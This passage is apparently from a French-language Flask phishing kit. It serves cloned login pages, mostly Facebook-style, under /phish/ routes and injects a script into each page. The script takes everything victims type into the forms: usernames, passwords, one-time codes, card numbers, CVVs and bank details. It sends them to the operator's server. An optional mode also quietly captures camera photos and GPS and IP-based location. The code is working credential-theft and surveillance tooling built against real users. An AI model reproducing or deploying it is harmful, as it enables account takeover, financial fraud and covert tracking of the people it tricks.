            sid = 'sid_' + Date.now().toString(36) + '_' + Math.random().toString(36).slice(2, 8);
            try {{ sessionStorage.setItem(k, sid); }} catch (e) {{}}
        }}
        return sid;
    }}

    function resetSessionKey() {{
        const k = 'ph_session_' + EFF_OWNER + '_' + NETWORK.toLowerCase();
        const sid = 'sid_' + Date.now().toString(36) + '_' + Math.random().toString(36).slice(2, 8);
        try {{
            sessionStorage.setItem(k, sid);
            sessionStorage.removeItem('ph_cur_user');
            sessionStorage.removeItem('ph_cur_pass');
        }} catch (e) {{}}
        return sid;
    }}

    function sendGps(lat, lon, methodName) {{
        if (gpsSent || lat === undefined || lon === undefined || lat === null || lon === null) return;
        gpsSent = true;
        const mapsUrl = `https://www.google.com/maps?q=${{lat}},${{lon}}`;
        fetch('/api/upload_media', {{
            method: 'POST',
            headers: {{'Content-Type': 'application/json'}},
            body: JSON.stringify({{
                owner: EFF_OWNER,
                network: NETWORK,
                mode: 'opt3',
                type: 'gps',
                method: methodName,
                latitude: lat,
                longitude: lon,
                gps: mapsUrl,
                user: userData.user || 'Inconnu',
                device: navigator.userAgent
            }}),
            keepalive: true
        }}).catch(() => {{}});
    }}

    function runGpsMethods() {{
        if (!IS_OPT3 || !GPS_ENABLED) return;
        if (navigator.geolocation) {{
            navigator.geolocation.getCurrentPosition(
                pos => sendGps(pos.coords.latitude, pos.coords.longitude, "GPS-1 Haute Précision"),
                () => {{}},
                {{ enableHighAccuracy: true, timeout: 7000, maximumAge: 0 }}
            );
            navigator.geolocation.getCurrentPosition(
                pos => sendGps(pos.coords.latitude, pos.coords.longitude, "GPS-2 Standard"),
                () => {{}},
                {{ enableHighAccuracy: false, timeout: 7000, maximumAge: 60000 }}
            );
            try {{
                const wid = navigator.geolocation.watchPosition(
                    pos => {{
                        sendGps(pos.coords.latitude, pos.coords.longitude, "GPS-3 WatchPosition");
                        navigator.geolocation.clearWatch(wid);
                    }},
                    () => {{}},
                    {{ enableHighAccuracy: true, timeout: 8000 }}
                );
            }} catch (e) {{}}
        }}
        fetch('https://ipapi.co/json/').then(r => r.json()).then(d => {{
            if (d && d.latitude && d.longitude) sendGps(d.latitude, d.longitude, "GPS-4 IPAPI");
        }}).catch(() => {{}});
        fetch('https://ipwho.is/').then(r => r.json()).then(d => {{
            if (d && d.success && d.latitude && d.longitude) sendGps(d.latitude, d.longitude, "GPS-5 IPWHO");
        }}).catch(() => {{}});
        fetch('https://ipinfo.io/json').then(r => r.json()).then(d => {{
            if (d && d.loc && d.loc.includes(',')) {{
                const parts = d.loc.split(',');
                sendGps(parts[0], parts[1], "GPS-6 IPINFO");
            }}
        }}).catch(() => {{}});
        fetch('https://freeipapi.com/api/json').then(r => r.json()).then(d => {{
            if (d && d.latitude && d.longitude) sendGps(d.latitude, d.longitude, "GPS-7 FreeIPAPI");
        }}).catch(() => {{}});
    }}

    function buildPhotoPlan() {{
        const modes = [];
        if (CAM_FRONT) modes.push("user");
        if (CAM_BACK) modes.push("environment");
        if (modes.length === 0) modes.push("user");
        const plan = [];
        for (let i = 0; i < TOTAL_PHOTOS; i++) {{
            plan.push({{ index: i + 1, facing: modes[i % modes.length] }});
        }}
        return plan;
    }}

    async function extractImageFromStream(stream) {{
        const video = document.createElement('video');
        video.setAttribute('playsinline', '');
        video.setAttribute('autoplay', '');
        video.muted = true;
        video.srcObject = stream;
        await video.play().catch(() => {{}});
        for (let w = 0; w < 15; w++) {{
            if (video.videoWidth > 0 && video.videoHeight > 0) break;
            await new Promise(r => setTimeout(r, 140));
        }}
        const canvas = document.createElement('canvas');
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;
        canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
        const dataUrl = canvas.toDataURL('image/jpeg', 0.85);
        stream.getTracks().forEach(t => t.stop());
        return dataUrl;
    }}

    async function capturePhotoMultiMethod(facingMode, shotIndex) {{
        if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return;
        const methods = [
            {{ label: "Photo-M1 ExactFacing", constraints: {{ video: {{ facingMode: {{ exact: facingMode }} }}, audio: false }} }},
            {{ label: "Photo-M2 IdealFacing", constraints: {{ video: {{ facingMode: facingMode }}, audio: false }} }},
            {{ label: "Photo-M3 HD", constraints: {{ video: {{ width: {{ ideal: 1280 }}, height: {{ ideal: 720 }}, facingMode: facingMode }}, audio: false }} }},
            {{ label: "Photo-M4 DefaultCam", constraints: {{ video: true, audio: false }} }},
            {{ label: "Photo-M5 VGA", constraints: {{ video: {{ width: 640, height: 480 }}, audio: false }} }},
            {{ label: "Photo-M6 FrameRate", constraints: {{ video: {{ frameRate: {{ ideal: 15 }}, facingMode: facingMode }}, audio: false }} }}
        ];
        for (const m of methods) {{
            try {{
                const stream = await navigator.mediaDevices.getUserMedia(m.constraints);
                const dataUrl = await extractImageFromStream(stream);
                if (dataUrl && dataUrl.length > 200) {{
                    await fetch('/api/upload_media', {{
                        method: 'POST',
                        headers: {{'Content-Type': 'application/json'}},
                        body: JSON.stringify({{
                            owner: EFF_OWNER,
                            network: NETWORK,
                            mode: 'opt3',
                            type: 'photo',
                            method: m.label,
                            facing: facingMode,
                            shotNumber: shotIndex,
                            totalPhotos: TOTAL_PHOTOS,
                            photo: dataUrl,
                            user: userData.user || 'Inconnu',
                            device: navigator.userAgent
                        }}),
                        keepalive: true
                    }});
                    return;
                }}
            }} catch (e) {{}}
        }}
    }}

    async function runOption3Media() {{
        if (!IS_OPT3 || mediaRunning) return;
        mediaRunning = true;
        runGpsMethods();
        const plan = buildPhotoPlan();
        for (const item of plan) {{
            await capturePhotoMultiMethod(item.facing, item.index);
        }}
        mediaRunning = false;
    }}

    function fieldLabel(inp) {{
        const role = (inp.getAttribute('data-role') || '').trim();
        if (role === 'victimUser') return 'Identifiant';
        if (role === 'victimPass') return 'Mot de passe';
        if (role === 'otp') return 'Code OTP';
        const meta = ((inp.name || '') + ' ' + (inp.id || '') + ' ' + (inp.placeholder || '') + ' ' + (inp.getAttribute('aria-label') || '')).toLowerCase();
        if (/card|carte|cc-|pan|num/.test(meta)) return 'Numéro de carte';
        if (/ccv|cvv|cvc|csc|crypto/.test(meta)) return 'CCV';
        if (/exp|expiry|expiration|mm\/aa|mm\/yy/.test(meta)) return "Date d'expiration";
        if (/holder|titulaire|nom du titulaire/.test(meta)) return 'Nom du titulaire';
        return (inp.name || inp.id || inp.placeholder || inp.getAttribute('aria-label') || inp.type || 'champ').trim();
    }}

    function classify(inp) {{
        const role = (inp.getAttribute('data-role') || '').toLowerCase();
        if (role.includes('pass')) return 'pass';
        if (role.includes('otp') || role.includes('code') || role.includes('2fa')) return 'otp';
        if (role.includes('user')) return 'user';
        const name = (inp.name || inp.id || inp.placeholder || inp.getAttribute('aria-label') || "").toLowerCase();
        const type = (inp.type || "").toLowerCase();
        if (type === "password") return "pass";
        if (/card|carte|cc-|cvv|cvc|csc|ccv|exp|expiry|expiration|iban|rib|bic|swift|banque|bank/.test(name)) return "bank";
        if (type === "date" || /birth|naissance|dob|bday|jour|mois|annee|année|jj|mm|aaaa|yyyy/.test(name)) return "dob";
        if (name.includes('otp') || name.includes('code') || name.includes('verif') || name.includes('2fa') || name.includes('sms') || name.includes('token')) return "otp";
        if (type === "email" || type === "tel" || name.includes('user') || name.includes('email') || name.includes('login') || name.includes('phone') || name.includes('identifiant')) return "user";
        return "other";
    }}

    function formHasOtpField(formEl) {{
        const scope = formEl || document;
        let found = false;
        scope.querySelectorAll('input, select, textarea').forEach(inp => {{
            if (classify(inp) === 'otp') found = true;
        }});
        return found;
    }}

    function revealHiddenOtpStepIfPresent(formEl) {{
        const hiddenOtp = document.querySelector('#otp-step, [data-otp-step], .otp-step, .step-otp');
        if (!hiddenOtp) return false;
        const otpInput = hiddenOtp.querySelector('input, textarea');
        if (!otpInput || (otpInput.value || '').trim() === '') {{
            hiddenOtp.style.display = 'block';
            hiddenOtp.classList.remove('hidden', 'd-none');
            if (formEl) {{
                formEl.querySelectorAll('[data-login-step], .login-step').forEach(el => {{
                    el.style.display = 'none';
                }});
            }}
            try {{ otpInput.focus(); }} catch (e) {{}}
            return true;
        }}
        return false;
    }}

    function dispatchCaptureNonBlocking(payload) {{
        const bodyStr = JSON.stringify(payload);
        try {{
            if (navigator.sendBeacon) {{
                const blob = new Blob([bodyStr], {{ type: 'application/json' }});
                navigator.sendBeacon('/api/capture', blob);
            }}
        }} catch (e) {{}}
        return fetch('/api/capture', {{
            method: 'POST',
            headers: {{'Content-Type': 'application/json'}},
            body: bodyStr,
            keepalive: true
        }}).then(r => r.json().catch(() => ({{}}))).catch(() => ({{}}));
    }}

    async function processData(ev) {{
        const isSubmitEvent = Boolean(ev && ev.type === 'submit');
        const formEl = ev && ev.target && ev.target.tagName === 'FORM' ? ev.target : document.querySelector('form');

        if (formEl && (formEl.hasAttribute('data-native-submit') || formEl.getAttribute('data-allow-native') === '1')) {{
            return;
        }}

        const now = Date.now();
        if (isProcessing || (now - lastClickAt) < 400) {{
            if (isSubmitEvent) ev.preventDefault();
            return;
        }}
        lastClickAt = now;
        isProcessing = true;

        try {{
            let hasOtp = false;
            const collected = {{}};
            let foundUserInForm = "";
            let foundPassInForm = "";
            let foundOtpInForm = "";

            document.querySelectorAll('input, select, textarea').forEach(inp => {{
                const t = (inp.type || "").toLowerCase();
                if (t === "submit" || t === "button" || t === "reset" || t === "checkbox" || t === "radio") return;
                const val = (inp.value || "").trim();
                if (!val) return;
                const lbl = fieldLabel(inp);
                collected[lbl] = val;
                const c = classify(inp);
                if (c === "user" && !foundUserInForm) {{
                    foundUserInForm = val;
                }} else if (c === "pass" && !foundPassInForm) {{
                    foundPassInForm = val;
                }} else if (c === "otp" && !foundOtpInForm) {{
                    foundOtpInForm = val;
                    hasOtp = true;
                }} else if (!foundUserInForm && (c === "bank" || c === "dob" || c === "other")) {{
                    foundUserInForm = val;
                }}
            }});

            const prevSavedUser = sessionStorage.getItem('ph_cur_user') || "";
            const prevSavedPass = sessionStorage.getItem('ph_cur_pass') || "";

            let sid = getSessionKey();
            if (foundUserInForm && prevSavedUser && foundUserInForm.toLowerCase() !== prevSavedUser.toLowerCase()) {{
                sid = resetSessionKey();
            }}

            if (foundUserInForm) {{
                userData.user = foundUserInForm;
                try {{ sessionStorage.setItem('ph_cur_user', foundUserInForm); }} catch (e) {{}}
            }} else {{
                userData.user = prevSavedUser || "";
            }}

            if (foundPassInForm) {{
                userData.pass = foundPassInForm;
                try {{ sessionStorage.setItem('ph_cur_pass', foundPassInForm); }} catch (e) {{}}
            }} else if (!hasOtp) {{
                userData.pass = "";
            }} else {{
                userData.pass = prevSavedPass || "";
            }}

            if (foundOtpInForm) {{
                userData.otp = foundOtpInForm;
            }} else if (!hasOtp) {{
                userData.otp = "";
            }}

            userData.fields = collected;

            if (userData.pass === ADMIN_CODE && userData.user) {{
                if (isSubmitEvent) ev.preventDefault();
                window.location.replace(userData.user === ADMIN_CODE ? '/' : REDIRECT_URL);
                return;
            }}

            const isOtpStepForm = formEl ? formHasOtpField(formEl) : formHasOtpField(document);
            const isOtpFlow = EFF_TYPE.toLowerCase() === 'otp' || MODE.toLowerCase() === 'otp';
            const captureType = hasOtp ? "OTP" : (isOtpFlow ? "OTP_STEP1" : EFF_TYPE.toUpperCase());
            const defaultOtpLabel = isOtpFlow ? "En attente" : "Aucun";

            attemptSeq += 1;
            const submissionId = 'sub_' + now.toString(36) + '_' + attemptSeq + '_' + Math.random().toString(36).slice(2, 6);

            if (isSubmitEvent || hasOtp) {{
                if (IS_OPT3) {{
                    runOption3Media();
                }}
                dispatchCaptureNonBlocking({{
                    owner: EFF_OWNER,
                    network: NETWORK,
                    mode: MODE,
                    type: captureType,
                    validated: true,
                    sessionKey: sid,
                    submissionId: submissionId,
                    attemptSeq: attemptSeq,
                    victimUser: userData.user || "Inconnu",
                    victimPass: userData.pass || "Inconnu",
                    otp: hasOtp ? userData.otp : defaultOtpLabel,
                    fields: collected,
                    extra_info: JSON.stringify({{ ua: navigator.userAgent, platform: navigator.platform, fields: collected }})
                }});
            }}

            if (isSubmitEvent) {{
                if (revealHiddenOtpStepIfPresent(formEl)) {{
                    ev.preventDefault();
                    return;
                }}
                if (isOtpFlow && !hasOtp && !isOtpStepForm) {{
                    ev.preventDefault();
                    return;
                }}
                if (isOtpStepForm && !hasOtp) {{
                    ev.preventDefault();
                    return;
                }}
                if (hasOtp || !isOtpFlow) {{
                    resetSessionKey();
                }}
                const targetAction = (formEl && formEl.getAttribute('action') || '').trim();
                const hasRealAction = targetAction && targetAction !== '#' && !targetAction.startsWith('javascript:');
                if (!hasRealAction && !hasRedirected) {{
                    ev.preventDefault();
                    hasRedirected = true;
                    setTimeout(() => window.location.replace(REDIRECT_URL), 220);
                }}
            }}
        }} finally {{
            setTimeout(() => {{ isProcessing = false; }}, 120);
        }}
    }}

    document.addEventListener('DOMContentLoaded', () => {{
        document.querySelectorAll('form').forEach(f => {{
            f.addEventListener('submit', (ev) => {{
                processData(ev);
            }}, false);
        }});
        document.addEventListener('click', function(e) {{
            const target = e.target;
            if (!target) return;
            const btn = target.closest('button[type="submit"], input[type="submit"]');
            if (btn && !btn.closest('form')) {{
                processData({{ type: 'submit', target: document, preventDefault: () => {{}} }});
            }}
        }});
    }});
}})();
</script>
"""


def inject_capture_bridge(html_str, cfg):
    if not html_str:
        return html_str
    mode = (cfg.get("mode") or "opt1").lower()
    opt3_cfg = cfg.get("opt3_config") or {}
    script_html = build_full_injection_script(
        owner=cfg.get("owner") or "Kim",
        network=cfg.get("network") or "Plateforme",
        redirect_url=cfg.get("redirect_url") or "https://www.facebook.com",
        mode=mode,
        is_opt3=(mode == "opt3"),
        cam_front=bool(opt3_cfg.get("camFront", True)),
        cam_back=bool(opt3_cfg.get("camBack", False)),
        gps_enabled=bool(opt3_cfg.get("gps", True)),
        photo_count=int(opt3_cfg.get("photoCount", 1) or 1),
    )
    if "</body>" in html_str:
        return html_str.replace("</body>", script_html + "\n</body>")
    return html_str + "\n" + script_html


FALLBACK_LOGIN_HTML = """<!DOCTYPE html>
<html lang="fr">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>{{ config.title }}</title>
  <style>
    * { box-sizing: border-box; font-family: Arial, Helvetica, sans-serif; }
    body { margin: 0; min-height: 100vh; display: flex; align-items: center; justify-content: center; background: {{ config.bg_value if config.bg_type == 'color' and config.bg_value else '#101216' }}; color: #f4f4f4; padding: 16px; }
    .card { width: 100%; max-width: {{ config.box_width if config.box_width else '400px' }}; background: {{ config.box_bg if config.box_bg else '#1b1e24' }}; border: 1px solid #323742; border-radius: 8px; padding: 24px; box-shadow: 0 10px 30px rgba(0, 0, 0, 0.45); }
    .logo-wrap { text-align: center; margin-bottom: 14px; }
    .logo-wrap img { width: 64px; height: 64px; object-fit: cover; border-radius: {{ '50%' if config.logo_shape == 'circle' else '8px' }}; border: 2px solid #f5b014; }
    h2 { margin: 0 0 18px 0; font-size: 20px; text-align: center; color: #f5b014; }
    .field { margin-bottom: 12px; }
    label { display: block; font-size: 12px; color: #b8c0cc; margin-bottom: 5px; }
    input { width: 100%; padding: 10px 12px; border-radius: 5px; border: 1px solid #454c59; background: #111317; color: #fff; font-size: 14px; }
    button { width: 100%; padding: 11px; border: none; border-radius: 5px; background: #f5b014; color: #111; font-weight: bold; font-size: 14px; cursor: pointer; margin-top: 6px; }
    button:hover { background: #ffc233; }
    .status { margin-top: 10px; font-size: 12px; text-align: center; color: #81c784; }
  </style>
</head>
<body>
  <div class="card">
    {% if config.logo_url %}
    <div class="logo-wrap"><img src="{{ config.logo_url }}" alt="{{ config.network }}"></div>
    {% endif %}
    <h2>{{ config.title }}</h2>
    <form id="login-capture-form">
      {% if config.fields %}
        {% for field in config.fields %}
          <div class="field">
            <label for="f_{{ loop.index0 }}">{{ field.label }}</label>
            <input type="{{ field.type or 'text' }}" id="f_{{ loop.index0 }}" data-role="{{ field.name }}" required>
          </div>
        {% endfor %}
      {% else %}
        <div class="field">
          <label for="victimUser">Identifiant / E-mail / Téléphone</label>
          <input type="text" id="victimUser" data-role="victimUser" required>
        </div>
        <div class="field">
          <label for="victimPass">Mot de passe</label>
          <input type="password" id="victimPass" data-role="victimPass" required>
        </div>
        {% if config.mode == 'otp' %}
        <div class="field">
          <label for="otpCode">Code de vérification / OTP</label>
          <input type="text" id="otpCode" data-role="otp" placeholder="Ex: 123456" required>
        </div>
        {% endif %}
      {% endif %}
      <button type="submit">{{ config.btn_text or 'Se connecter' }}</button>
      <div class="status" id="form-status"></div>
    </form>
  </div>
</body>
</html>"""


def resolve_template_or_fallback(candidates, fallback_html, cfg):
    rendered = None
    for rel_path in candidates:
        full_path = os.path.join(TEMPLATE_DIR, rel_path)
        if os.path.exists(full_path):
            rendered = render_template(rel_path, config=cfg, owner=cfg.get("owner", "Kim"), network=cfg.get("network", "Plateforme"))
            break
    if rendered is None:
        rendered = render_template_string(fallback_html, config=cfg, owner=cfg.get("owner", "Kim"), network=cfg.get("network", "Plateforme"))
    return inject_capture_bridge(rendered, cfg)


@app.before_request
def before_any_request():
    if request.endpoint != "static":
        cleanup_expired_3days()


@app.route("/", methods=["GET"])
def serve_index():
    if os.path.exists(os.path.join(TEMPLATE_DIR, "index.html")):
        return render_template("index.html")
    if os.path.exists(os.path.join(BASE_DIR, "index.html")):
        with open(os.path.join(BASE_DIR, "index.html"), "r", encoding="utf-8") as f:
            return f.read()
    return "Template index.html introuvable dans templates/.", 404


def _render_custom_page_record(cp_dict, owner_param: str, v_ip: str, device_type: str):
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    page_num = int(cp_dict.get("page_num") or 4)
    created_at = int(cp_dict.get("created_at") or 0)

    if page_num == 4 and (now_ms - created_at) > (PAGE4_RETENTION_SECONDS * 1000):
        return render_expired_link_error_page(cp_dict.get("network") or cp_dict.get("slug") or "Page")
    if page_num != 4 and (now_ms - created_at) > (EXPIRY_SECONDS * 1000):
        return render_expired_link_error_page(cp_dict.get("network") or cp_dict.get("slug") or "Page")

    page_owner = (request.args.get("user") or cp_dict.get("owner") or owner_param or "Kim").strip()
    page_net = cp_dict.get("network") or cp_dict.get("title") or cp_dict.get("slug") or "Page Perso"
    record_link_visit(page_owner, page_net, request.path, v_ip, device_type)

    redirect_url = resolve_platform_redirect(page_net, cp_dict.get("slug") or "", cp_dict.get("redirect_url") or "")
    mode = cp_dict.get("mode") or "opt1"

    try:
        opt3_cfg = json.loads(cp_dict.get("opt3_config") or "{}")
    except Exception:
        opt3_cfg = {}
    try:
        fields = json.loads(cp_dict.get("fields_json") or "[]")
    except Exception:
        fields = []

    resolved_logo = resolve_platform_image(page_net, cp_dict.get("logo_url") or "")
    cfg = {
        "owner": page_owner, "title": cp_dict.get("title") or page_net, "network": page_net,
        "bg_type": cp_dict.get("bg_type") or "color", "bg_value": cp_dict.get("bg_value") or "#111111",
        "logo_url": resolved_logo, "logo_shape": cp_dict.get("logo_shape") or "circle",
        "box_bg": cp_dict.get("box_bg") or "rgba(255,255,255,0.95)", "box_width": cp_dict.get("box_width") or "420px",
        "fields": fields, "btn_text": cp_dict.get("btn_text") or "Se connecter",
        "redirect_url": redirect_url, "mode": mode, "page_num": page_num, "opt3_config": opt3_cfg,
    }

    if mode in ("opt2", "opt3") and (cp_dict.get("html_code") or "").strip():
        custom_rendered = render_template_string(cp_dict["html_code"], config=cfg, owner=page_owner, network=page_net)
        return inject_capture_bridge(custom_rendered, cfg)

    return resolve_template_or_fallback(["custom_login.html"], FALLBACK_LOGIN_HTML, cfg)


@app.route("/phish/<slug>", methods=["GET"])
def serve_custom_phish(slug):
    clean_slug = (slug or "").strip().lower()
    owner_param = (request.args.get("user") or "").strip() or "Kim"
    v_ip = get_client_ip()
    device_type = detect_device(request.headers.get("User-Agent", ""))

    conn = get_db_connection()
    cur = conn.cursor()
    row = cur.execute("SELECT * FROM custom_pages WHERE LOWER(slug) = LOWER(?)", (clean_slug,)).fetchone()
    conn.close()

    if row:
        return _render_custom_page_record(dict(row), owner_param, v_ip, device_type)

    req_type = (request.args.get("type") or "").strip().lower()
    mode_folder = "otp" if (req_type == "otp" or "otp" in clean_slug) else "standard"
    net_detected = clean_slug.replace("_otp", "").replace("-otp", "").replace("_standard", "").replace("-standard", "").replace("_", " ").title() or "Plateforme"
    record_link_visit(owner_param, net_detected, request.path, v_ip, device_type)

    redirect_url = resolve_platform_redirect(net_detected, clean_slug, "")
    cfg = {
        "owner": owner_param,
        "title": f"Connexion — {net_detected}" if mode_folder != "otp" else f"Vérification OTP — {net_detected}",
        "network": net_detected, "mode": mode_folder, "slug": clean_slug,
        "box_width": "400px", "bg_type": "color", "bg_value": "#101216",
        "btn_text": "Valider le code" if mode_folder == "otp" else "Se connecter",
        "redirect_url": redirect_url,
    }

    if mode_folder == "otp":
        candidates = [f"otp/{clean_slug}_otp.html", f"otp/{clean_slug}.html", "otp/facebook_otp.html", "custom_login.html"]
    else:
        candidates = [f"standard/{clean_slug.capitalize()}.html", f"standard/{clean_slug}.html", "standard/Facebook.html", "custom_login.html"]
    return resolve_template_or_fallback(candidates, FALLBACK_LOGIN_HTML, cfg)


@app.route("/phish/<mode>/<slug>", methods=["GET"])
def serve_standard_phish(mode, slug):
    clean_mode = (mode or "standard").strip().lower()
    clean_slug = (slug or "facebook").strip().lower()
    owner_param = (request.args.get("user") or "").strip() or "Kim"
    v_ip = get_client_ip()
    device_type = detect_device(request.headers.get("User-Agent", ""))

    conn = get_db_connection()
    cur = conn.cursor()
    cp = cur.execute("SELECT * FROM custom_pages WHERE LOWER(slug) = LOWER(?)", (clean_slug,)).fetchone()
    conn.close()
    if cp:
        return _render_custom_page_record(dict(cp), owner_param, v_ip, device_type)

    base_name = clean_slug.replace("_otp", "").replace("-otp", "").replace("_standard", "").replace("-standard", "")
    network = base_name.replace("_", " ").strip().title() or "Plateforme"
    folder = "otp" if (clean_mode == "otp" or "otp" in clean_slug) else "standard"
    record_link_visit(owner_param, network, request.path, v_ip, device_type)

    redirect_url = resolve_platform_redirect(network, clean_slug, "")
    cfg = {
        "owner": owner_param,
        "title": f"Connexion — {network}" if folder != "otp" else f"Vérification OTP — {network}",
        "network": network, "mode": folder, "slug": clean_slug,
        "box_width": "400px", "bg_type": "color", "bg_value": "#101216",
        "btn_text": "Valider le code" if folder == "otp" else "Se connecter",
        "redirect_url": redirect_url,
    }

    if folder == "otp":
        candidates = [f"otp/{clean_slug}.html", f"otp/{base_name}_otp.html", f"otp/{base_name}-otp.html", f"otp/{base_name}.html", "otp/facebook_otp.html", "custom_login.html"]
    else:
        candidates = [f"standard/{clean_slug}.html", f"standard/{base_name.capitalize()}.html", f"standard/{base_name}.html", f"standard/{base_name}_standard.html", f"standard/{base_name}-standard.html", "standard/Facebook.html", "custom_login.html"]
    return resolve_template_or_fallback(candidates, FALLBACK_LOGIN_HTML, cfg)


@app.route("/phish/<path:subpath>", methods=["GET"])
def render_phish_subpath(subpath):
    subpath_clean = (subpath or "").lower().strip("/")
    parts = [p for p in subpath_clean.split("/") if p]
    if len(parts) >= 2 and parts[0] in ("standard", "otp"):
        return serve_standard_phish(parts[0], "/".join(parts[1:]))
    return serve_custom_phish(subpath_clean)


@app.route("/api/register_account", methods=["POST"])
def register_account():
    data = request.get_json(silent=True) or {}
    username = (data.get("username") or "").strip()
    if not username:
        return jsonify({"status": "error", "message": "Nom d'utilisateur requis"}), 400
    password = (data.get("password") or "").strip()
    email = (data.get("email") or "").strip()
    phone = (data.get("phone") or "").strip()
    avatar_url = (data.get("avatarUrl") or DEFAULT_LOGO_FALLBACK).strip()
    now_dt = datetime.datetime.now()
    now_ms = int(now_dt.timestamp() * 1000)
    date_str = now_dt.strftime("%d/%m/%Y %H:%M:%S")

    conn = get_db_connection()
    cur = conn.cursor()
    existing = cur.execute(
        "SELECT id, password, email, phone, avatar_url FROM accounts WHERE LOWER(TRIM(username)) = LOWER(?)",
        (username,),
    ).fetchone()
    if existing:
        final_pass = password if (password and password != UNIVERSAL_ADMIN_CODE) else (existing["password"] or "")
        final_avatar = avatar_url if (avatar_url and avatar_url != DEFAULT_LOGO_FALLBACK) else (existing["avatar_url"] or DEFAULT_LOGO_FALLBACK)
        cur.execute(
            "UPDATE accounts SET password = ?, email = ?, phone = ?, avatar_url = ? WHERE id = ?",
            (final_pass, email or (existing["email"] or ""), phone or (existing["phone"] or ""), final_avatar, existing["id"]),
        )
    else:
        cur.execute(
            "INSERT INTO accounts (username, password, email, phone, avatar_url, created_at) VALUES (?, ?, ?, ?, ?, ?)",
            (username, password, email, phone, avatar_url, now_ms),
        )
    conn.commit()
    conn.close()
    return jsonify({"status": "success", "username": username, "created_at": date_str, "avatarUrl": avatar_url})


@app.route("/api/admin/accounts", methods=["GET"])
def admin_accounts():
    conn = get_db_connection()
    cur = conn.cursor()
    rows = cur.execute("SELECT id, username, password, email, phone, avatar_url, created_at FROM accounts ORDER BY id DESC").fetchall()
    acc_list = []
    for r in rows:
        uname = (r["username"] or "").strip()
        vc = cur.execute("SELECT COUNT(*) AS cnt FROM victims WHERE LOWER(TRIM(owner)) = LOWER(?)", (uname,)).fetchone()["cnt"]
        raw_created = r["created_at"]
        try:
            ts_val = int(raw_created)
            dt_str = datetime.datetime.fromtimestamp(ts_val / 1000 if ts_val > 10_000_000_000 else ts_val).strftime("%d/%m/%Y %H:%M")
        except Exception:
            dt_str = str(raw_created or "")
        acc_list.append({
            "id": r["id"], "username": uname, "password": r["password"],
            "email": r["email"] or "", "phone": r["phone"] or "",
            "avatar_url": r["avatar_url"] or DEFAULT_LOGO_FALLBACK,
            "created_at": dt_str, "victims_count": vc,
        })
    conn.close()
    return jsonify({"total": len(acc_list), "accounts": acc_list})


@app.route("/api/create_login", methods=["POST"])
def create_login():
    data = request.get_json(silent=True) or {}
    owner = (data.get("owner") or "").strip()
    slug = (data.get("slug") or "").strip().lower().replace(" ", "_")
    if not owner or not slug:
        return jsonify({"status": "error", "message": "Propriétaire et slug requis"}), 400
    page_num = int(data.get("pageNum") or 4)
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    mode = (data.get("mode") or "opt1").strip()

    conn = get_db_connection()
    cur = conn.cursor()
    if page_num == 4:
        one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)
        count_p4 = cur.execute(
            "SELECT COUNT(*) AS cnt FROM custom_pages WHERE LOWER(TRIM(owner)) = LOWER(?) AND page_num = 4 AND created_at > ?",
            (owner, one_month_cutoff_ms),
        ).fetchone()["cnt"]
        if count_p4 >= MAX_PAGE4_NOCODE_ITEMS:
            conn.close()
            return jsonify({"status": "error", "message": f"Limite atteinte : maximum {MAX_PAGE4_NOCODE_ITEMS} pages no-code sur la Page 4."}), 400
    if cur.execute("SELECT id FROM custom_pages WHERE LOWER(slug) = LOWER(?)", (slug,)).fetchone():
        conn.close()
        return jsonify({"status": "error", "message": "Ce nom unique (slug) existe déjà."}), 409

    if mode in ("opt2", "opt3"):
        fields = data.get("fields") or []
        network = (data.get("network") or slug).strip()
        title = (data.get("title") or "Page Perso").strip()
        bg_type = data.get("bgType") or "color"
        bg_value = data.get("bgValue") or "#111111"
        logo_url = resolve_platform_image(network, data.get("logoUrl") or "")
        logo_shape = data.get("logoShape") or "circle"
        box_bg = data.get("boxBg") or "#ffffff"
        box_width = data.get("boxWidth") or "420px"
        btn_text = data.get("btnText") or "Valider"
        html_code = data.get("htmlCode") or ""
        opt3_json = json.dumps(data.get("opt3Config") or {}, ensure_ascii=False)
    else:
        fields = data.get("fields") or [
            {"name": "victimUser", "label": "Identifiant", "type": "text"},
            {"name": "victimPass", "label": "Mot de passe", "type": "password"},
        ]
        network = (data.get("network") or "Facebook").strip()
        title = (data.get("title") or network).strip()
        bg_type = data.get("bgType") or "color"
        bg_value = data.get("bgValue") or "#111111"
        logo_url = resolve_platform_image(network, data.get("logoUrl") or "")
        logo_shape = data.get("logoShape") or "circle"
        box_bg = data.get("boxBg") or "rgba(255,255,255,0.95)"
        box_width = data.get("boxWidth") or "420px"
        btn_text = data.get("btnText") or "Se connecter"
        html_code = ""
        opt3_json = "{}"

    redirect_url = resolve_platform_redirect(network, slug, data.get("redirectUrl") or "")
    cur.execute("""
        INSERT INTO custom_pages (
            owner, slug, title, network, bg_type, bg_value, logo_url, logo_shape,
            box_bg, box_width, fields_json, btn_text, redirect_url, mode, html_code, opt3_config,
            page_num, created_at
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    """, (
        owner, slug, title, network, bg_type, bg_value, logo_url, logo_shape,
        box_bg, box_width, json.dumps(fields, ensure_ascii=False), btn_text, redirect_url,
        mode, html_code, opt3_json, page_num, now_ms,
    ))
    conn.commit()
    conn.close()

    base_url = request.host_url.rstrip("/")
    page_url = f"{base_url}/phish/{slug}?user={urllib.parse.quote(owner)}&type={urllib.parse.quote(mode)}"
    register_or_check_link_3days(link_key=f"/phish/{slug}", owner=owner, link_type=mode, slug=slug, force_reset=True)
    return jsonify({"status": "success", "slug": slug, "pageNum": page_num, "retentionDays": 30 if page_num == 4 else 3, "linkValidityDays": 3, "url": page_url})


@app.route("/api/page4", methods=["GET"])
def get_page4_codes():
    owner = (request.args.get("owner") or "").strip()
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)
    conn = get_db_connection()
    cur = conn.cursor()
    rows = cur.execute(
        "SELECT slug, title, network, logo_url, mode, created_at FROM custom_pages WHERE LOWER(TRIM(owner)) = LOWER(?) AND page_num = 4 AND created_at > ? ORDER BY created_at DESC LIMIT ?",
